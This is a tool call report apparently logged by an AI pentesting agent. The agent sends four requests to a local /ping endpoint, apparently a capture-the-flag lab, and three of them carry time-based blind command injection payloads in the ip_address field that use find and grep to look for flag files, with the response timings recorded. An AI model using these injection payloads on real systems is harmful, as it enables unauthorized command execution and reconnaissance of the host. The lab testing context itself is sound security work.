# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MqB5ui4Xl9IouelDd9EDEEVnHB
- **Identifier**: validate_find_semantics

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 1
delay-seconds: 0
form:
    ip_address: '{{params(payload)}}'
fuzztag: true
https: auto
max-body-size: 4096
max-requests: 4
method: POST
query: {}
redirect-times: 3
runtime_id: b57dc3d1-f0dd-43a4-8b39-0ac8afe184bc
timeout: 20
url: http://127.0.0.1:32835/ping
variables:
    payload:
        - 127.0.0.1
        - 127.0.0.1; if find / -maxdepth 2 -name 'flag*' >/dev/null 2>&1; then sleep 2; fi; sleep 2
        - 127.0.0.1; sleep 2; if find / -maxdepth 2 -name 'flag*' >/dev/null 2>&1; then sleep 4; fi
        - 127.0.0.1; if grep -rqi flag / --include='*.txt' -l >/dev/null 2>&1; then sleep 4; fi
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 281,
      "duration_ms": 1052,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/ping",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /ping HTTP/1.1\r\nHost: 127.0.0.1:32835\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 20\r\n\r\nip_address=127.0.0.1",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 264,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nServer: Werkzeug/3.0.6 Python/3.8.20\r\nDate: Mon, 30 Nov 2026 19:47:20 GMT\r\nContent-Type: text/html; charset=utf-8\r\nConnection: close\r\nContent-Length: 281\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003ePing Result\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"/static/styles.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003ch1\u003ePing Result for 127.0.0.1\u003c/h1\u003e\n        \u003cpre\u003eHost is reachable!\u003c/pre\u003e\n    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-184666486.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nServer: Werkzeug/3.0.6 Python/3.8.20\r\nDate: Mon, 30 Nov 2026 19:47:20 GMT\r\nContent-Type: text/html; charset=utf-8\r\nConnection: close\r\nContent-Length: 281\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003ePing Result\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"/static/styles.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003ch1\u003ePing Result for 127.0.0.1\u003c/h1\u003e\n        \u003cpre\u003eHost is reachable!\u003c/pre\u003e\n    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e",
      "response_received": true,
      "response_size": 455,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32835/ping"
    },
    {
      "artifact_error": null,
      "body_size": 379,
      "duration_ms": 5055,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/ping",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /ping HTTP/1.1\r\nHost: 127.0.0.1:32835\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 126\r\n\r\nip_address=127.0.0.1%3B+if+find+%2F+-maxdepth+2+-name+%27flag%2A%27+%3E%2Fdev%2Fnull+2%3E%261%3B+then+sleep+2%3B+fi%3B+sleep+2",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 371,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nServer: Werkzeug/3.0.6 Python/3.8.20\r\nDate: Mon, 30 Nov 2026 19:47:26 GMT\r\nContent-Type: text/html; charset=utf-8\r\nConnection: close\r\nContent-Length: 379\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003ePing Result\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"/static/styles.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003ch1\u003ePing Result for 127.0.0.1; if find / -maxdepth 2 -name \u0026#39;flag*\u0026#39; \u0026gt;/dev/null 2\u0026gt;\u0026amp;1; then sleep 2; fi; sleep 2\u003c/h1\u003e\n        \u003cpre\u003eHost is reachable!\u003c/pre\u003e\n    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2193461092.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nServer: Werkzeug/3.0.6 Python/3.8.20\r\nDate: Mon, 30 Nov 2026 19:47:26 GMT\r\nContent-Type: text/html; charset=utf-8\r\nConnection: close\r\nContent-Length: 379\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003ePing Result\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"/static/styles.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003ch1\u003ePing Result for 127.0.0.1; if find / -maxdepth 2 -name \u0026#39;flag*\u0026#39; \u0026gt;/dev/null 2\u0026gt;\u0026amp;1; then sleep 2; fi; sleep 2\u003c/h1\u003e\n        \u003cpre\u003eHost is reachable!\u003c/pre\u003e\n    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e",
      "response_received": true,
      "response_size": 553,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32835/ping"
    },
    {
      "artifact_error": null,
      "body_size": 379,
      "duration_ms": 7076,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/ping",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /ping HTTP/1.1\r\nHost: 127.0.0.1:32835\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 126\r\n\r\nip_address=127.0.0.1%3B+sleep+2%3B+if+find+%2F+-maxdepth+2+-name+%27flag%2A%27+%3E%2Fdev%2Fnull+2%3E%261%3B+then+sleep+4%3B+fi",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 371,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nServer: Werkzeug/3.0.6 Python/3.8.20\r\nDate: Mon, 30 Nov 2026 19:47:33 GMT\r\nContent-Type: text/html; charset=utf-8\r\nConnection: close\r\nContent-Length: 379\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003ePing Result\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"/static/styles.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003ch1\u003ePing Result for 127.0.0.1; sleep 2; if find / -maxdepth 2 -name \u0026#39;flag*\u0026#39; \u0026gt;/dev/null 2\u0026gt;\u0026amp;1; then sleep 4; fi\u003c/h1\u003e\n        \u003cpre\u003eHost is reachable!\u003c/pre\u003e\n    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-4187465879.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nServer: Werkzeug/3.0.6 Python/3.8.20\r\nDate: Mon, 30 Nov 2026 19:47:33 GMT\r\nContent-Type: text/html; charset=utf-8\r\nConnection: close\r\nContent-Length: 379\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003ePing Result\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"/static/styles.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003ch1\u003ePing Result for 127.0.0.1; sleep 2; if find / -maxdepth 2 -name \u0026#39;flag*\u0026#39; \u0026gt;/dev/null 2\u0026gt;\u0026amp;1; then sleep 4; fi\u003c/h1\u003e\n        \u003cpre\u003eHost is reachable!\u003c/pre\u003e\n    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e",
      "response_received": true,
      "response_size": 553,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32835/ping"
    },
    {
      "artifact_error": null,
      "body_size": 375,
      "duration_ms": 5379,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/ping",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /ping HTTP/1.1\r\nHost: 127.0.0.1:32835\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 122\r\n\r\nip_address=127.0.0.1%3B+if+grep+-rqi+flag+%2F+--include%3D%27%2A.txt%27+-l+%3E%2Fdev%2Fnull+2%3E%261%3B+then+sleep+4%3B+fi",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 367,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nServer: Werkzeug/3.0.6 Python/3.8.20\r\nDate: Mon, 30 Nov 2026 19:47:38 GMT\r\nContent-Type: text/html; charset=utf-8\r\nConnection: close\r\nContent-Length: 375\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003ePing Result\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"/static/styles.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003ch1\u003ePing Result for 127.0.0.1; if grep -rqi flag / --include=\u0026#39;*.txt\u0026#39; -l \u0026gt;/dev/null 2\u0026gt;\u0026amp;1; then sleep 4; fi\u003c/h1\u003e\n        \u003cpre\u003eHost is reachable!\u003c/pre\u003e\n    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-826161099.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nServer: Werkzeug/3.0.6 Python/3.8.20\r\nDate: Mon, 30 Nov 2026 19:47:38 GMT\r\nContent-Type: text/html; charset=utf-8\r\nConnection: close\r\nContent-Length: 375\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003ePing Result\u003c/title\u003e\n    \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"/static/styles.css\"\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003cdiv class=\"container\"\u003e\n        \u003ch1\u003ePing Result for 127.0.0.1; if grep -rqi flag / --include=\u0026#39;*.txt\u0026#39; -l \u0026gt;/dev/null 2\u0026gt;\u0026amp;1; then sleep 4; fi\u003c/h1\u003e\n        \u003cpre\u003eHost is reachable!\u003c/pre\u003e\n    \u003c/div\u003e\n\u003c/body\u003e\n\u003c/html\u003e",
      "response_received": true,
      "response_size": 549,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32835/ping"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-25220403.txt",
  "request_completed_count": 4,
  "request_count": 4,
  "request_sent_count": 4,
  "response_received_count": 4,
  "status_code_distribution": {
    "200": 4
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 4 requests, concurrent=1 ===
[info] [1/4] http://127.0.0.1:32835/ping -> status=200, body=281 bytes, duration=1052ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [2/4] http://127.0.0.1:32835/ping -> status=200, body=379 bytes, duration=5055ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [3/4] http://127.0.0.1:32835/ping -> status=200, body=379 bytes, duration=7076ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [4/4] http://127.0.0.1:32835/ping -> status=200, body=375 bytes, duration=5379ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-25220403.txt
[info] === Batch Request Summary ===
Total: 4, Sent: 4, Responses: 4, Filtered: 0, Transport errors: 0
Status distribution: map[200:4]

--- Request #1 ---
URL: http://127.0.0.1:32835/ping
Path: /ping
HTTPS: false
Status: 200
Size: 281 bytes
Duration: 1052ms
request #1 packet (preview):
POST /ping HTTP/1.1
Host: 127.0.0.1:32835
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 20

ip_address=127.0.0.1
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-184666486.txt
Response:
HTTP/1.1 200 OK
Server: Werkzeug/3.0.6 Python/3.8.20
Date: Mon, 30 Nov 2026 19:47:20 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 281

<!DOCTYPE html>
<html>
<head>
    <title>Ping Result</title>
    <link rel="stylesheet" type="text/css" href="/static/styles.css">
</head>
<body>
    <div class="container">
        <h1>Ping Result for 127.0.0.1</h1>
        <pre>Host is reachable!</pre>
    </div>
</body>
</html>

--- Request #2 ---
URL: http://127.0.0.1:32835/ping
Path: /ping
HTTPS: false
Status: 200
Size: 379 bytes
Duration: 5055ms
request #2 packet (preview):
POST /ping HTTP/1.1
Host: 127.0.0.1:32835
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 126

ip_address=127.0.0.1%3B+if+find+%2F+-maxdepth+2+-name+%27flag%2A%27+%3E%2Fdev%2Fnull+2%3E%261%3B+then+sleep+2%3B+fi%3B+sleep+2
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2193461092.txt
Response:
HTTP/1.1 200 OK
Server: Werkzeug/3.0.6 Python/3.8.20
Date: Mon, 30 Nov 2026 19:47:26 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 379

<!DOCTYPE html>
<html>
<head>
    <title>Ping Result</title>
    <link rel="stylesheet" type="text/css" href="/static/styles.css">
</head>
<body>
    <div class="container">
        <h1>Ping Result for 127.0.0.1; if find / -maxdepth 2 -name &#39;flag*&#39; &gt;/dev/null 2&gt;&amp;1; then sleep 2; fi; sleep 2</h1>
        <pre>Host is reachable!</pre>
    </div>
</body>
</html>

--- Request #3 ---
URL: http://127.0.0.1:32835/ping
Path: /ping
HTTPS: false
Status: 200
Size: 379 bytes
Duration: 7076ms
request #3 packet (preview):
POST /ping HTTP/1.1
Host: 127.0.0.1:32835
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 126

ip_address=127.0.0.1%3B+sleep+2%3B+if+find+%2F+-maxdepth+2+-name+%27flag%2A%27+%3E%2Fdev%2Fnull+2%3E%261%3B+then+sleep+4%3B+fi
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-4187465879.txt
Response:
HTTP/1.1 200 OK
Server: Werkzeug/3.0.6 Python/3.8.20
Date: Mon, 30 Nov 2026 19:47:33 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 379

<!DOCTYPE html>
<html>
<head>
    <title>Ping Result</title>
    <link rel="stylesheet" type="text/css" href="/static/styles.css">
</head>
<body>
    <div class="container">
        <h1>Ping Result for 127.0.0.1; sleep 2; if find / -maxdepth 2 -name &#39;flag*&#39; &gt;/dev/null 2&gt;&amp;1; then sleep 4; fi</h1>
        <pre>Host is reachable!</pre>
    </div>
</body>
</html>

--- Request #4 ---
URL: http://127.0.0.1:32835/ping
Path: /ping
HTTPS: false
Status: 200
Size: 375 bytes
Duration: 5379ms
request #4 packet (preview):
POST /ping HTTP/1.1
Host: 127.0.0.1:32835
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 122

ip_address=127.0.0.1%3B+if+grep+-rqi+flag+%2F+--include%3D%27%2A.txt%27+-l+%3E%2Fdev%2Fnull+2%3E%261%3B+then+sleep+4%3B+fi
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-826161099.txt
Response:
HTTP/1.1 200 OK
Server: Werkzeug/3.0.6 Python/3.8.20
Date: Mon, 30 Nov 2026 19:47:38 GMT
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 375

<!DOCTYPE html>
<html>
<head>
    <title>Ping Result</title>
    <link rel="stylesheet" type="text/css" href="/static/styles.css">
</head>
<body>
    <div class="container">
        <h1>Ping Result for 127.0.0.1; if grep -rqi flag / --include=&#39;*.txt&#39; -l &gt;/dev/null 2&gt;&amp;1; then sleep 4; fi</h1>
        <pre>Host is reachable!</pre>
    </div>
</body>
</html>

=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /ping | 200 | 281 | 1052ms | 
2 | /ping | 200 | 379 | 5055ms | 
3 | /ping | 200 | 379 | 7076ms | 
4 | /ping | 200 | 375 | 5379ms | 

[info] multi-packet summary: requests=4, sent=4, responses=4, filtered=0, errors=0, status=map[200:4]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/38_session_20261201_b57dc/task_react-http12700132835almost_blind_co-3MqApyPF/tool_calls/6_do_http_request_validate_find_semantics/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/38_session_20261201_b57dc/task_react-http12700132835almost_blind_co-3MqApyPF/tool_calls/6_do_http_request_validate_find_semantics/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/38_session_20261201_b57dc/task_react-http12700132835almost_blind_co-3MqApyPF/tool_calls/6_do_http_request_validate_find_semantics/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/38_session_20261201_b57dc/task_react-http12700132835almost_blind_co-3MqApyPF/tool_calls/6_do_http_request_validate_find_semantics/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/38_session_20261201_b57dc/task_react-http12700132835almost_blind_co-3MqApyPF/tool_calls/6_do_http_request_validate_find_semantics/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/38_session_20261201_b57dc/task_react-http12700132835almost_blind_co-3MqApyPF/tool_calls/6_do_http_request_validate_find_semantics/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/38_session_20261201_b57dc/task_react-http12700132835almost_blind_co-3MqApyPF/tool_calls/6_do_http_request_validate_find_semantics/manifest.json)
